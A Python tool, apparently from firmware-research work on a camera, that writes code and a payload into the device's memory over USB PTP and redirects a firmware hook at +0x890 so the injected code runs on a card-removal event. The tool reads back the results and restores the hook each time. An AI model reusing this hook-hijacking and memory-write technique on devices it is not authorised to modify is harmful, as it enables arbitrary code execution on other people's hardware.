    _emit("CMD", OP_RDWR, [PLACE_OFF], "pre-payload placement block A")
    _emit("CMD", OP_RDWR, [PLACE_OFF + 0x10], "pre-payload placement block B")
    _emit("CMD", OP_RDWR, [0x10000 | HOOK_OFF] + hook_block(PLACE_VA),
          f"install the host payload {PLACE_VA:#010x} in [+0x890]")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "verify hook = host payload")
    _emit("CMD", OP_RDWR, [0x121A], "pre-payload-pop heads")
    _emit("PAUSE", comment="OWNER: remove the card (the payload should run)")
    _emit("CMD", OP_RDWR, [PLACE_OFF + 0x1C], "COUNTER read (+0xA1A; expect 0x5A5A0000 + n)")
    _emit("CMD", OP_RDWR, [0x121A], "post-payload heads (n from the walk pair)")
    _emit("CMD", OP_RDWR, [0x3F0], "post-payload COLDDATA tail sum block")
    _emit("CMD", OP_RDWR, [PLACE_OFF], "post-payload placement block A (must be unchanged)")
    _emit("CMD", OP_RDWR, [PLACE_OFF + 0x10], "post-payload placement block B")
    _emit("CMD", OP_RDWR, [0x10000 | HOOK_OFF] + FAMILY,
          "RESTORE the installed hook family BEFORE the reseat")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "verify restore = 0x4005B90C")
    _emit("PAUSE", comment="OWNER: reinsert the card")
    print()
    _emit("STEP", comment="4 final reads")
    _emit("CMD", OP_RDWR, [PLACE_OFF + 0x1C], "final COUNTER read")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "final hook block")
    _emit("CMD", OP_RDWR, [PLACE_OFF], "final placement block A")
    _emit("CMD", OP_CLOSE, [], "CloseSession")
    print("# dry run complete - nothing was sent")
    return 0


def _plan_emit_writes(prefix: str, base: int, blocks: list[list[int]]) -> None:
    for i, b in enumerate(blocks):
        off = base + 16 * i
        _emit("CMD", OP_RDWR, [0x10000 | off] + list(b),
              f"{prefix} {i:02d} -> {REC_BASE + off:#010x}")


def _plan_emit_reads(prefix: str, base: int, count: int) -> None:
    for i in range(count):
        off = base + 16 * i
        _emit("CMD", OP_RDWR, [off], f"{prefix} {i:02d} [+0x{off:04X}]")


def plan_readout() -> int:
    """Print the T-245 read-out round; send nothing.

    P0 baseline (family, heads, placement AND output-region stability double-reads,
    COLDDATA tail) -> P1 the 18 code + 26 output pre-state writes and their
    read-back verification -> P2 the merged pop under 0x40002740 (the free must
    happen; the counter/MAGIC/slots must NOT move) -> P3 the payload pop under
    0x40E4E900 and the read-back sweep -> P4 final reads.  Abort on the first
    mismatch; the family is restored and verified before every reseat cue.
    """
    print("# T-245 read-out round (menu 2b) - DRY RUN. No USB access. No device writes.")
    print(f"# slice REC={REC_BASE:#010x}; window write offsets 0x0000..0xFFFF; "
          f"nothing below 0x{RECORD_HI:X}")
    print(f"# read-out image {RO_CODE_LEN} B (70 words) sha256 {RO_IMAGE_SHA256}")
    print(f"# code off={RO_A_OFF:#06x} VA={RO_A_VA:#010x}; {RO_CODE_BLOCKS} x 16-B "
          f"install blocks -> off {RO_A_OFF + RO_INSTALL_LEN:#06x}")
    print(f"# output off={RO_OUT_OFF:#06x} VA={RO_OUT_VA:#010x}; {RO_OUT_LEN} B = "
          f"{RO_CAP} x 44-B slots + a 56-B trailer + 8 B pad, "
          f"{RO_OUT_BLOCKS} x 16-B blocks")
    print("# 48 write commands: 18 code + 26 output pre-state + 2 hook installs + 2 restores.")
    print("# Every write is a fixed offset + fixed value and is verified by read-back;")
    print("# abort on the first mismatch; the family is restored BEFORE every reseat cue.")
    print()
    _emit("STEP", comment="0 baseline: family, heads, placement + output stability double-reads, tail")
    _emit("CMD", OP_OPEN, [1], "OpenSession(1)")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "baseline: hook block [+0x122A] (must be the family)")
    _emit("CMD", OP_RDWR, [RO_HEADS_OFF], "baseline: free head / in-use head [+0x121A]")
    _emit("CMD", OP_RDWR, [RO_A_OFF], "placement read #1 (stability)")
    _emit("CMD", OP_RDWR, [RO_A_OFF + (RO_CODE_BLOCKS - 1) * 16],
          "placement tail block read #1 (stability)")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "separator read: hook block")
    _emit("CMD", OP_RDWR, [RO_A_OFF], "placement read #2 (must equal #1)")
    _emit("CMD", OP_RDWR, [RO_A_OFF + (RO_CODE_BLOCKS - 1) * 16],
          "placement tail block read #2 (must equal #1)")
    _plan_emit_reads("output stability read #1", RO_OUT_OFF, RO_OUT_BLOCKS)
    _emit("CMD", OP_RDWR, [HOOK_OFF], "separator read: hook block")
    _plan_emit_reads("output stability read #2 (must equal #1)", RO_OUT_OFF, RO_OUT_BLOCKS)
    _emit("CMD", OP_RDWR, [RO_TAIL_OFF], "baseline: COLDDATA tail sum block [+0x3F0]")
    print()
    _emit("STEP", comment="1 write + verify the 18 code blocks and the 26 output pre-state blocks")
    _plan_emit_writes("WRITE code block", RO_A_OFF, readout_install_blocks())
    _plan_emit_reads("verify code block", RO_A_OFF, RO_CODE_BLOCKS)
    _plan_emit_writes("WRITE output pre-state block", RO_OUT_OFF, readout_prestate_blocks())
    _plan_emit_reads("verify output block", RO_OUT_OFF, RO_OUT_BLOCKS)
    print()
    _emit("STEP", comment="2 the merged pop: one invocation does DCCSW + ICIALLU; the payload must NOT run")
    _emit("CMD", OP_RDWR, [0x10000 | HOOK_OFF] + hook_block(MERGED_GADGET),
          f"install merged gadget {MERGED_GADGET:#010x} in [+0x890]")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "verify hook = merged gadget")
    _emit("CMD", OP_RDWR, [RO_A_OFF], "freshness: code first block")
    _emit("CMD", OP_RDWR, [RO_A_OFF + (RO_CODE_BLOCKS - 1) * 16], "freshness: code last block")
    _emit("CMD", OP_RDWR, [RO_HEADS_OFF], "pre-merged-pop heads (baseline for the must-move check)")
    _emit("PAUSE", comment="OWNER: remove the card (card-OUT unmount); the merged pop runs")
    _emit("CMD", OP_RDWR, [RO_HEADS_OFF], "post-merged-pop heads (MUST differ from pre)")
    _emit("CMD", OP_RDWR, [RO_STATE_OFF],
          "post-merged-pop state: counter/index/last/pad (counter MUST be the seed; index/last 0)")
    _plan_emit_reads("post-merged-pop output (must equal the P1 pre-state)", RO_OUT_OFF, RO_OUT_BLOCKS)
    _plan_emit_reads("post-merged-pop code", RO_A_OFF, RO_CODE_BLOCKS)
    _emit("CMD", OP_RDWR, [HOOK_OFF], "post-merged-pop hook block")
    _emit("CMD", OP_RDWR, [0x10000 | HOOK_OFF] + FAMILY,
          "RESTORE the installed hook family BEFORE the reseat")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "verify restore = 0x4005B90C")
    _emit("PAUSE", comment="OWNER: reinsert the card (card-IN mount) and wait for it to settle")
    _plan_emit_reads("post-mount output (must equal the P1 pre-state)", RO_OUT_OFF, RO_OUT_BLOCKS)
    print()
    _emit("STEP", comment="3 the payload pop under the read-out payload, then the read-back sweep")
    _plan_emit_reads("pre-payload code", RO_A_OFF, RO_CODE_BLOCKS)
    _emit("CMD", OP_RDWR, [0x10000 | HOOK_OFF] + hook_block(RO_A_VA),
          f"install the read-out payload {RO_A_VA:#010x} in [+0x890]")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "verify hook = read-out payload")
    _emit("CMD", OP_RDWR, [RO_A_OFF], "freshness: code first block")
    _emit("CMD", OP_RDWR, [RO_A_OFF + (RO_CODE_BLOCKS - 1) * 16], "freshness: code last block")
    _emit("CMD", OP_RDWR, [RO_HEADS_OFF],
          "pre-payload heads (the trailer's F0/U0 reference: T-245 section 8 check 7)")
    _emit("PAUSE", comment="OWNER: remove the card (the payload runs once per freed node)")
    _emit("CMD", OP_RDWR, [RO_STATE_OFF], "COUNTER/INDEX/LAST/pad read (+0xD86)")
    _plan_emit_reads("post-payload output (the 26-block capture)", RO_OUT_OFF, RO_OUT_BLOCKS)
    _emit("CMD", OP_RDWR, [RO_HEADS_OFF], "post-payload heads")
    _emit("CMD", OP_RDWR, [RO_TAIL_OFF], "post-payload COLDDATA tail sum block")
    _emit("CMD", OP_RDWR, [0x10000 | HOOK_OFF] + FAMILY,
          "RESTORE the installed hook family BEFORE the reseat")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "verify restore = 0x4005B90C")
    _emit("PAUSE", comment="OWNER: reinsert the card")
    _plan_emit_reads("post-mount output (must equal the post-pop capture)", RO_OUT_OFF, RO_OUT_BLOCKS)
    print()
    _emit("STEP", comment="4 final reads and the T-245 section 8 classification")
    _emit("CMD", OP_RDWR, [RO_STATE_OFF],
          "final counter/index/last/pad (must equal the post-pop capture)")
    _emit("CMD", OP_RDWR, [HOOK_OFF], "final hook block (must be the family)")
    _emit("CMD", OP_RDWR, [RO_HEADS_OFF], "final heads")
    _emit("CMD", OP_RDWR, [RO_TAIL_OFF], "final COLDDATA tail sum block")
    _emit("CMD", OP_CLOSE, [], "CloseSession")
    print("# dry run complete - nothing was sent")
    return 0


def _load_writer():
    """Import the validated PtpUsb framing from sidc-write.py (same directory)."""
    path = os.path.join(os.path.dirname(os.path.abspath(__file__)), "sidc-write.py")
    spec = importlib.util.spec_from_file_location("sidc_write_mod", path)
    if spec is None or spec.loader is None:
        raise RuntimeError(f"cannot load {path}")
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


# --- reseat resilience (T-240) ----------------------------------------------
# The camera drops and re-raises its USB connection on card-in (runbook §27,
# 2026-11-30), which kills any PTP session opened before the reseat.  The
# day-proven recovery is: release the stale handle, reset the USB port,
# re-find by VID/PID and open a fresh PTP session.  A reset is safe at any
# point of the round: the armed state persists across port resets (card in or
# out) and the +0x890 family is restored+verified before every owner reseat
# cue, so re-issuing a command after a reopen can only repeat an idempotent
# fixed-offset write (every write here is followed by a read-back).
RECONNECT_RETRIES = 3          # (reset + find + open) attempts per reconnect
RECONNECT_BACKOFF_S = 0.5      # pause between failed reconnect attempts
RESET_SETTLE_S = 0.75          # settle time after a port reset
CLEANUP_RETRIES = 5            # the restore-first cleanup gets a wider budget
EXIT_LINK_LOST = 70            # the link could not be re-established
EXIT_CLEANUP_FAILED = 71       # the hook could not be verified restored


def is_disconnect(exc: BaseException) -> bool:
    """True for a stale-handle USB error (ENODEV / "No such device").

    Scoped deliberately: libusb raises usb.core.USBError (an OSError) with
    errno 19 when the handle's device is gone.  Timeouts, protocol stalls and
    every other USB error are NOT treated as disconnects; they propagate and
    abort the round exactly as before the patch.
    """
    if not isinstance(exc, OSError):
        return False
    if getattr(exc, "errno", None) == 19:
        return True
    return "No such device" in str(exc)


class LinkLost(RuntimeError):
    """No PTP session could be re-established within the bounded budget."""


class _StaleSession(RuntimeError):
    """OpenSession answered 0x201E: the camera still holds tid 1."""


class Link:
    """One PTP session over USB that survives the camera's reseat re-enumeration.

    Two layers, both required (T-240 R1):
      * proactive: reconnect() at startup and at every owner-pause resumption;
      * reactive: read16/write16 re-establish the link once when a command hits
        a stale handle (USBError 19), then re-issue that command.
    Every write is a fixed value at a fixed offset followed by a read-back
    verification, so re-issuing one after a reopen cannot half-apply a change.
    """

    def __init__(self, factory, port_reset, log_fn=None,
                 retries: int = RECONNECT_RETRIES,
                 backoff_s: float = RECONNECT_BACKOFF_S, sleep=None):
        self._factory = factory          # () -> a PtpUsb-like transport
        self._port_reset = port_reset    # () -> None; reset + re-find + settle
        self._log = log_fn or log
        self.retries = retries
        self.backoff_s = backoff_s
        self._sleep = sleep or time.sleep
        self._p = None

    # -- handle lifecycle ---------------------------------------------------
    def _drop(self) -> None:
        p, self._p = self._p, None
        if p is not None:
            try:
                p.close()
            except Exception:
                pass

    def _open(self) -> None:
        p = self._p
        p.cmd(OP_OPEN, [1])
        code, tid, _ = p.read_reply()
        if code == 0x201E:
            raise _StaleSession("OpenSession 0x201E: the camera still holds tid 1")
        if code != 0x2001:
            raise RuntimeError(f"OpenSession failed: {code:#06x}")
        self._log(f"OpenSession OK (tid {tid})")

    def reconnect(self, reason: str, retries: int | None = None) -> None:
        """Release the stale handle, port-reset, re-find and open a session."""
        budget = self.retries if retries is None else retries
        self._log(f"reconnect: {reason}")
        self._drop()
        last: BaseException | None = None
        for attempt in range(1, budget + 1):
            try:
                self._port_reset()
                self._p = self._factory()
                self._open()
                self._log(f"reconnect: fresh session (attempt {attempt}/{budget})")
                return
            except _StaleSession as exc:
                # R3: another port reset is the proven cure for a held tid 1.
                last = exc
                self._drop()
                self._log(f"reconnect: {exc} — another port reset ({attempt}/{budget})")
            except Exception as exc:
                last = exc
                self._drop()
                self._log(f"reconnect: attempt {attempt}/{budget} failed: {exc}")
                if attempt < budget:
                    self._sleep(self.backoff_s)
        raise LinkLost(f"no session after {budget} attempts: {last}")

    # -- commands -----------------------------------------------------------
    def _op(self, fn, label: str):
        if self._p is None:
            self.reconnect(f"no live handle for {label}")
        try:
            return fn(self._p)
        except Exception as exc:
            if not is_disconnect(exc):
                raise
            self._log(f"{label}: the handle went stale ({exc})")
            self.reconnect(f"USB disconnect during {label}")
            try:
                return fn(self._p)
            except Exception as exc2:
                if is_disconnect(exc2):
                    raise LinkLost(
                        f"{label}: the link dropped again after a reopen: {exc2}") from exc2
                raise

    def read16(self, offset: int):
        return self._op(lambda p: p.read16(offset), f"read16 {offset:#06x}")

    def write16(self, offset: int, words: list[int]):
        return self._op(lambda p: p.write16(offset, list(words)), f"write16 {offset:#06x}")

    def close_session(self) -> None:
        """Best effort: the camera refuses CloseSession with 0x200A (informational)."""
        p = self._p
        if p is None:
            return
        try:
            p.close_session()
        except Exception as exc:
            self._log(f"CloseSession best-effort failed (ignored): {exc}")

    def close(self) -> None:
        self._drop()


def _usb_port_reset() -> None:
    """Port-reset the camera and let it settle (the day-proven recovery)."""
    import usb.core  # imported here so --plan/--check-image never touch USB
    dev = usb.core.find(idVendor=VID, idProduct=PID)
    if dev is None:
        raise RuntimeError("camera not found (04cb:030a)")
    dev.reset()
    time.sleep(RESET_SETTLE_S)


def _default_confirm() -> None:
    input("press Enter when done ... ")


def _pause(text: str, link: "Link | None" = None, confirm=None) -> None:
    """An owner cue: wait for the owner, then reopen the device proactively.

    The callbacks are resolved at call time so the stub suite can drive the
    round without stdin; --run uses input() and the real port reset.
    """
    log(text)
    try:
        (confirm or _default_confirm)()
    except EOFError:
        pass
    if link is not None:
        link.reconnect("owner action complete: reopen the device")


def restore_hook(link: "Link") -> bool:
    """Write the installed family over the +0x890 hook block and verify it.

    The verification outcome is always logged, success and failure alike: a
    silent safety-critical restore is exactly the F66 logging gap.
    """
    code, _ = link.write16(HOOK_OFF, FAMILY)
    code2, params = link.read16(HOOK_OFF)
    ok = code == 0x2001 and code2 == 0x2001 and list(params[1:5]) == FAMILY
    log("RESTORE +0x890 hook family: "
        + ("PASS - read back as the installed family" if ok else
           "FAIL - the slot did not read back as the installed family"))
    return ok


def run_round(link: "Link", confirm=None, merged: bool = False,
              readout: bool = False) -> int:
    """Owner-gated live round.  Every failure path restores the hook first.

    The link must already hold a session (run_live opens it).  A link that
    cannot be re-established aborts through the restore-first cleanup; a
    cleanup that cannot verify the restore says so loudly and returns non-zero.

    ``merged=True`` selects the T-241 two-pop variant (0x40002740); the default
    three-pop round (0x40002618 then 0x40002720) is byte-for-byte unchanged.
    ``readout=True`` selects the T-245 read-out round (merged pop + payload pop
    + the read-back sweep); it is a third variant, not a modifier of the other
    two, and the CLI refuses --merged together with --readout.
    """
    state: dict[str, bool] = {"hook_dirty": False}
    rc = 0                      # only read by _cleanup; a raised body keeps its exception
    try:
        if readout:
            rc = _round_body_readout(link, state, confirm)
        else:
            rc = (_round_body_merged if merged else _round_body)(link, state, confirm)
    except LinkLost as exc:
        log(f"ABORT: the camera link could not be re-established: {exc}")
        rc = EXIT_LINK_LOST
    finally:
        rc = _cleanup(link, state, rc)
    return rc


def _round_body(link: "Link", state: dict[str, bool], confirm=None) -> int:
    """The validated command sequence (T-236 A8); unchanged by the T-240 patch."""

    def write_hook(words: list[int]) -> bool:
        state["hook_dirty"] = True      # dirty until a read-back proves otherwise
        code, _ = link.write16(HOOK_OFF, words)
        code2, params = link.read16(HOOK_OFF)
        ok = code == 0x2001 and code2 == 0x2001 and list(params[1:5]) == list(words)
        state["hook_dirty"] = not ok
        return ok

    def restore() -> bool:
        ok = write_hook(FAMILY)
        log("RESTORE +0x890 hook family: "
            + ("PASS - read back as the installed family" if ok else
               "FAIL - the slot did not read back as the installed family"))
        return ok

    def install(target: int, label: str) -> bool:
        ok = write_hook(hook_block(target))
        log(f"{label}: {'installed' if ok else 'FAILED'}")
        return ok

    def read_heads():
        code, params = link.read16(0x121A)
        if code != 0x2001 or len(params) != 5:
            return None
        return params[1], params[2]

    def read_payload():
        c1, p1 = link.read16(PLACE_OFF)
        c2, p2 = link.read16(PLACE_OFF + 0x10)
        if c1 != 0x2001 or c2 != 0x2001 or len(p1) != 5 or len(p2) != 5:
            return None
        return list(p1[1:5]) + list(p2[1:5])

    def payload_ok(label: str, exempt_counter: bool = False) -> bool:
        got = read_payload()
        if not payload_image_ok(got, exempt_counter):
            log(f"ABORT: {label}: the payload bytes are not the A6 image")
            return False
        return True

    code, params = link.read16(HOOK_OFF)
    if code != 0x2001 or list(params[1:5]) != FAMILY:
        log("ABORT: the baseline hook block is not the installed family")
        return 10
    # A1 stability double-read, separated by the head read.
    first = read_payload()
    heads0 = read_heads()
    second = read_payload()
    if first is None or second is None or first != second:
        log(f"ABORT: the placement is not stable (first={first}, second={second})")
        return 11
    log(f"placement stable: {' '.join(f'{w:08X}' for w in first)}")
    # write + verify the payload
    code, _ = link.write16(PLACE_OFF, PAYLOAD_WORDS[0:4])
    code2, _ = link.write16(PLACE_OFF + 0x10, PAYLOAD_WORDS[4:8])
    if code != 0x2001 or code2 != 0x2001 or not payload_ok("write verify"):
        log("ABORT: payload write/verify failed")
        return 12
    log("payload written and verified")

    for idx, (target, label) in enumerate([(GADGET_D, "D gadget"), (GADGET_I, "I gadget")]):
        if not install(target, label):
            return 20 + idx
        _pause("OWNER: remove the card now (card-OUT); wait for the event to settle",
               link, confirm)
        log(f"{label} post heads: {read_heads()}")
        if not payload_ok(f"{label} post-pop"):
            restore()
            return 40 + idx
        if not restore():
            log("ABORT: restore after the gadget failed")
            return 30 + idx
        _pause("OWNER: reinsert the card; wait for the mount to settle", link, confirm)
        if not payload_ok(f"{label} post-mount"):
            return 41 + idx

    if not payload_ok("pre-payload"):
        return 50
    if not install(PLACE_VA, "payload"):
        return 51
    _pause("OWNER: remove the card now (the payload should run)", link, confirm)
    code, params = link.read16(PLACE_OFF + 0x1C)
    counter = params[1] if code == 0x2001 and len(params) == 5 else None
    log(f"COUNTER: {counter if counter is None else hex(counter)} (seed {COUNTER_SEED:#x})")
    log(result_line(counter))
    log(f"post-payload heads: {read_heads()}")
    if not restore():
        log("ABORT: final restore failed — do NOT reseat until the hook is verified")
        return 60
    _pause("OWNER: reinsert the card", link, confirm)
    code, params = link.read16(PLACE_OFF + 0x1C)
    final = params[1] if code == 0x2001 and len(params) == 5 else None
    log(f"final counter: {'read failed' if final is None else hex(final)}")
    log(result_line(final))
    return 0


def _round_body_merged(link: "Link", state: dict[str, bool], confirm=None) -> int:
    """T-241 two-pop round: one merged pop (0x40002740), then the payload pop.

    P0 baseline (the T-236 stability double-read), P1 shim write+verify, P2 ONE
    pop under 0x40002740 (its post-pop heads MUST differ from the pre-pop read:
    that is the live proof that the merged invocation ran and returned >= 0),
    P3 ONE pop under the host shim (the counter/heads/COLDDATA-tail reads), P4
    final reads.  The +0x890 family is restored and verified before every
    reseat cue, exactly as in the default round.

    0x40002740 is UNREFERENCED resident code (0 indexed callers, 0 raw
    B/BL/BLX(imm), no literal, no dispatcher-table entry).  This round would be
    its first-ever call; that is the variant's distinct qualitative risk and
    the reason the default plan keeps the two referenced gadgets.
    """

    def write_hook(words: list[int]) -> bool:
        state["hook_dirty"] = True      # dirty until a read-back proves otherwise
        code, _ = link.write16(HOOK_OFF, words)
        code2, params = link.read16(HOOK_OFF)
        ok = code == 0x2001 and code2 == 0x2001 and list(params[1:5]) == list(words)
        state["hook_dirty"] = not ok
        return ok

    def restore() -> bool:
        ok = write_hook(FAMILY)
        log("RESTORE +0x890 hook family: "
            + ("PASS - read back as the installed family" if ok else
               "FAIL - the slot did not read back as the installed family"))
        return ok

    def install(target: int, label: str) -> bool:
        ok = write_hook(hook_block(target))
        log(f"{label}: {'installed' if ok else 'FAILED'}")
        return ok

    def read_heads():
        code, params = link.read16(0x121A)
        if code != 0x2001 or len(params) != 5:
            return None
        return params[1], params[2]

    def read_payload():
        c1, p1 = link.read16(PLACE_OFF)
        c2, p2 = link.read16(PLACE_OFF + 0x10)
        if c1 != 0x2001 or c2 != 0x2001 or len(p1) != 5 or len(p2) != 5:
            return None
        return list(p1[1:5]) + list(p2[1:5])

    def payload_ok(label: str, exempt_counter: bool = False) -> bool:
        got = read_payload()
        if not payload_image_ok(got, exempt_counter):
            log(f"ABORT: {label}: the payload bytes are not the A6 image")
            return False
        return True

    def read_counter():
        code, params = link.read16(PLACE_OFF + 0x1C)
        if code != 0x2001 or len(params) != 5:
            return None
        return params[1]

    def heads_moved(pre, post) -> bool:
        return pre is not None and post is not None and pre != post

    # -- P0 baseline (unchanged T-236 structure) ------------------------------
    code, params = link.read16(HOOK_OFF)
    if code != 0x2001 or list(params[1:5]) != FAMILY:
        log("ABORT: the baseline hook block is not the installed family")
        return 10
    first = read_payload()
    heads0 = read_heads()
    second = read_payload()
    if first is None or second is None or first != second:
        log(f"ABORT: the placement is not stable (first={first}, second={second})")
        return 11
    log(f"placement stable: {' '.join(f'{w:08X}' for w in first)}")

    # -- P1 the shim (unchanged) ---------------------------------------------
    code, _ = link.write16(PLACE_OFF, PAYLOAD_WORDS[0:4])
    code2, _ = link.write16(PLACE_OFF + 0x10, PAYLOAD_WORDS[4:8])
    if code != 0x2001 or code2 != 0x2001 or not payload_ok("write verify"):
        log("ABORT: payload write/verify failed")
        return 12
    log("payload written and verified")

    # -- P2 the merged pop: ONE invocation does DCCSW + ICIALLU ---------------
    if not install(MERGED_GADGET, f"merged gadget {MERGED_GADGET:#010x}"):
        return 20
    heads_pre = read_heads()
    log(f"pre-merged-pop heads: {heads_pre}")
    _pause("OWNER: remove the card now (card-OUT); the merged pop runs DCCSW then ICIALLU",
           link, confirm)
    heads_post = read_heads()
    log(f"post-merged-pop heads: {heads_post}")
    if not heads_moved(heads_pre, heads_post):
        log(f"ABORT: the heads did not move at the merged pop (pre={heads_pre}, "
            f"post={heads_post}) - the merged invocation did not run, so no free "
            "happened; the hook was not proven")
        if not restore():
            log("ABORT: the hook restore after the no-free abort failed - do NOT reseat "
                "until the +0x890 slot is verified restored")
            return 30
        return 21
    if not payload_ok("merged post-pop"):
        if not restore():
            return 30
        return 22
    merged_counter = read_counter()
    log(f"merged post-pop counter: "
        f"{'read failed' if merged_counter is None else hex(merged_counter)} "
        f"(must stay the seed {COUNTER_SEED:#x})")
    if merged_counter is not None and merged_counter != COUNTER_SEED:
        log("ABORT: the counter moved during the merged pop - the payload must not "
            "have run (the hook never held the shim)")
        if not restore():
            return 30
        return 23
    if not restore():
        log("ABORT: restore after the merged pop failed - do NOT reseat until the "
            "+0x890 slot is verified restored")
        return 30
    _pause("OWNER: reinsert the card; wait for the mount to settle", link, confirm)
    if not payload_ok("merged post-mount"):
        return 31

    # -- P3 the payload pop under the host shim -------------------------------
    if not payload_ok("pre-payload"):
        return 40
    if not install(PLACE_VA, "payload"):
        return 41
    heads_pre = read_heads()
    log(f"pre-payload-pop heads: {heads_pre}")
    _pause("OWNER: remove the card now (the payload should run)", link, confirm)
    counter = read_counter()
    log(f"COUNTER: {counter if counter is None else hex(counter)} (seed {COUNTER_SEED:#x})")
    log(result_line(counter))
    heads_post = read_heads()
    log(f"post-payload heads: {heads_post}")
    code, tail = link.read16(0x3F0)
    log(f"post-payload COLDDATA tail: "
        f"{tail[1] if code == 0x2001 and len(tail) == 5 else 'read failed'}")
    if not heads_moved(heads_pre, heads_post):
        log(f"ABORT: the heads did not move at the payload pop (pre={heads_pre}, "
            f"post={heads_post}) - the hook did not run")
        if not restore():
            return 50
        return 42
    if not payload_ok("payload post-pop", exempt_counter=True):
        if not restore():
            return 50
        return 43
    if not restore():
        log("ABORT: final restore failed - do NOT reseat until the hook is verified")
        return 50
    _pause("OWNER: reinsert the card", link, confirm)

    # -- P4 final reads -------------------------------------------------------
    counter = read_counter()
    log(f"final counter: {'read failed' if counter is None else hex(counter)}")
    log(result_line(counter))
    code, params = link.read16(HOOK_OFF)
    log(f"final hook block: "
        f"{' '.join(f'{w:08X}' for w in params[1:5]) if code == 0x2001 else 'read failed'}")
    if not payload_ok("final", exempt_counter=True):
        return 44
    return 0


# --- T-245 read-out round: the read-back sweep and the live body -------------
def readout_result_line(sweep: dict) -> str:
    """The round's headline: the T-245 section 8 label and the marker triple."""
    label = sweep["label"]
    base = (f"counter {sweep['counter']:#010x} (n={sweep['n']}), "
            f"index {sweep['index']}/{RO_CAP}, magic {sweep['magic']:#010x}, "
            f"last {sweep['last']:#010x}")
    if label == "PASS":
        extra = ""
        if sweep["sparse"]:
            extra = (f"; SPARSE in-use chain after slot(s) {sweep['sparse']} - a "
                     "skipped node between freed ones (a PASS pattern, reported)")
        return f"ROUND RESULT: READOUT PASS - {base}{extra}"
    if label == "INCONCLUSIVE":
        return (f"ROUND RESULT: READOUT INCONCLUSIVE - {base}; the payload ran but the "
                "capture is not usable (re-plan; do not retry blindly)")
    return ("ROUND RESULT: READOUT ANOMALY - " + "; ".join(sweep["hard_failed"])
            + f" ({base}); stop, capture the numbers, do not run another pop")


def readout_sweep(state, blocks, pre_heads) -> dict:
    """Verify the read-back capture mechanically and classify it (T-245 section 8).

    ``state`` is the [COUNTER, INDEX, LAST, PAD] read at 0xD86, ``blocks`` the 26
    x 16-B output blocks, and ``pre_heads`` the (free, in-use) heads read
    immediately before the payload pop.  That last reference is the trailer's
    F0/U0: the merged pop has already pushed nodes, so it is NOT the P0 baseline
    (see the module docstring on the T-245 section 8 check-7 correction).

    A hard check failure yields ANOMALY, or INCONCLUSIVE when the capture is
    structurally empty (the payload ran, the data path did not produce a capture).
    A non-contiguous in-use chain is reported as SPARSE and does not fail: T-245
    section 8 declares a sparse run a PASS pattern.  Every check here runs against
    the captured words, so a corrupted ring, index or record fails it.
    """
    empty = {"counter": 0, "n": 0, "index": 0, "last": 0, "magic": 0, "sparse": []}
    if state is None or blocks is None or pre_heads is None:
        return dict(empty, label="INCONCLUSIVE", checks=[],
                    hard_failed=["the read-back capture is incomplete"])
    counter, index, last, pad = (int(x) & 0xFFFFFFFF for x in state)
    try:
        flat = readout_blocks_flat(blocks)
    except ValueError as exc:
        return dict(empty, label="ANOMALY", checks=[], hard_failed=[str(exc)],
                    counter=counter, index=index, last=last)

    pre = readout_prestate_words()

    def t(off: int) -> int:
        return flat[RO_TRAILER_WORD + off // 4]

    slots = [flat[RO_SLOT_WORDS * i: RO_SLOT_WORDS * (i + 1)] for i in range(RO_CAP)]
    free_heads = [s[10] for s in slots]
    magic = t(0x24)
    checks: list[dict] = []
    sparse_breaks: list[int] = []

    def add(name: str, ok: bool, detail: str = "", hard: bool = True) -> None:
        checks.append({"name": name, "ok": bool(ok), "detail": detail, "hard": hard})

    add("the 0xD86 read equals the trailer words in the 26-block sweep",
        [counter, index, last, pad] == flat[RO_COUNTER_WORD: RO_COUNTER_WORD + 4],
        f"state {counter:#x}/{index}/{last:#x}/{pad:#x}")

    n = None
    if counter >= RO_SEED and counter - RO_SEED < 0x10000:
        n = counter - RO_SEED
    add("counter = seed + n (seed 0x5A5A0000, 0 <= n < 0x10000)",
        n is not None, f"counter {counter:#010x} -> n {n}")
    if n is None:
        return {"label": "ANOMALY", "checks": checks,
                "hard_failed": [c["name"] for c in checks if c["hard"] and not c["ok"]],
                "counter": counter, "n": 0, "index": index, "last": last,
                "magic": magic, "sparse": []}

    k = min(n, RO_CAP)
    zero_slots = all(not any(s) for s in slots)
    zero_trailer = all(t(off) == 0 for off in
                       (0x00, 0x04, 0x08, 0x0C, 0x10, 0x14, 0x18, 0x1C, 0x20))
    ring_absent = all(fh == 0 for fh in free_heads)
    untouched = flat == pre

    if n == 0:
        add("n = 0: the output region is untouched except the seed", untouched)
        add("n = 0: MAGIC 0, INDEX 0, LAST 0, PAD 0",
            magic == 0 and index == 0 and last == 0 and pad == 0)
    else:
        add("MAGIC 0x52454144 (\"READ\") present", magic == RO_MAGIC,
            f"magic {magic:#010x}")
        add("INDEX = min(n, cap)", index == k, f"index {index}, min({n},{RO_CAP}) = {k}")
        add("the INDEX word in the trailer agrees", t(0x2C) == index)
        add("the COUNTER word in the trailer agrees", t(0x28) == counter)
        add("the LAST word in the trailer agrees", t(0x30) == last)
        add("the PAD words stayed zero", pad == 0 and t(0x34) == 0)
        add("every captured slot node is nonzero and word-aligned",
            all(slots[i][0] != 0 and slots[i][0] % 4 == 0 for i in range(k)))
        if n <= RO_CAP:
            add("LAST = the last captured slot's node (n <= cap)",
                last == slots[k - 1][0],
                f"last {last:#010x}, slot[{k - 1}].node {slots[k - 1][0]:#010x}")
        else:
            add("n > cap: LAST moved past slot 7 (the index stopped, the counter did not)",
                index == RO_CAP and last != slots[RO_CAP - 1][0],
                f"index {index}, last {last:#010x}, slot[7].node {slots[7][0]:#010x}")
        add("the trailer F0/U0 equal the pre-payload heads",
            (t(0x00), t(0x04)) == (int(pre_heads[0]) & 0xFFFFFFFF,
                                   int(pre_heads[1]) & 0xFFFFFFFF),
            f"trailer {t(0x00):#010x}/{t(0x04):#010x}, "
            f"heads {pre_heads[0]:#010x}/{pre_heads[1]:#010x}")
        add("every captured slot's rec equals the trailer rec",
            all(slots[i][8] == t(0x10) for i in range(k)), f"rec {t(0x10):#010x}")
